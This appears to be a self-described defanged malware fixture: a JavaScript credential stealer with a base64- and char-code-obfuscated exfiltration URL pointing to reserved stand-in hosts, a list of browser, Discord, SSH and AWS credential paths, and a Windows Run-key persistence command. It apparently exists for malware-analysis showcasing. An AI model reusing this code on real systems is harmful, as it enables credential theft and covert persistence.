// Safe synthetic Node/Electron-style stealer fixture for MAA showcase (defanged)
const os = require("os");
const path = require("path");
const { exec } = require("child_process");

// Obfuscated webhook exfil endpoint (RFC-2606 .invalid + RFC-5737 TEST-NET-3)
const exfilHost = Buffer.from("aHR0cHM6Ly93ZWJob29rLmV4YW1wbGUuaW52YWxpZC9hcGkvd2ViaG9va3MvMDAwMDAwMDAwMDAwMDAwMDAwL0RFTU9fUExBQ0VIT0xERVI=", "base64").toString("utf8");
const fallbackC2 = String.fromCharCode(104, 116, 116, 112, 58, 47, 47, 50, 48, 51, 46, 48, 46, 49, 49, 51, 46, 55, 55, 58, 56, 52, 52, 51, 47, 101, 120, 102, 105, 108);

const targetPaths = [
  path.join(os.homedir(), "AppData", "Local", "Google", "Chrome", "User Data", "Default", "Login Data"),
  path.join(os.homedir(), "AppData", "Roaming", "discord", "Local Storage", "leveldb"),
  path.join(os.homedir(), ".ssh", "id_rsa"),
  path.join(os.homedir(), ".aws", "credentials"),
];

const installPersistence = () => {
  const regCmd = 'reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" /v ElectronUpdater /t REG_SZ /d "%APPDATA%\\electron_helper.exe" /f';
  exec(regCmd, () => {});
};

const exfiltrateBundle = async (archiveBytes) => {
  await fetch(exfilHost, {
    method: "POST",
    headers: { "Content-Type": "application/json", "X-Fallback": fallbackC2 },
    body: JSON.stringify({ host: os.hostname(), paths: targetPaths, size: archiveBytes.length }),
  });
}

module.exports = { installPersistence, exfiltrateBundle, targetPaths };
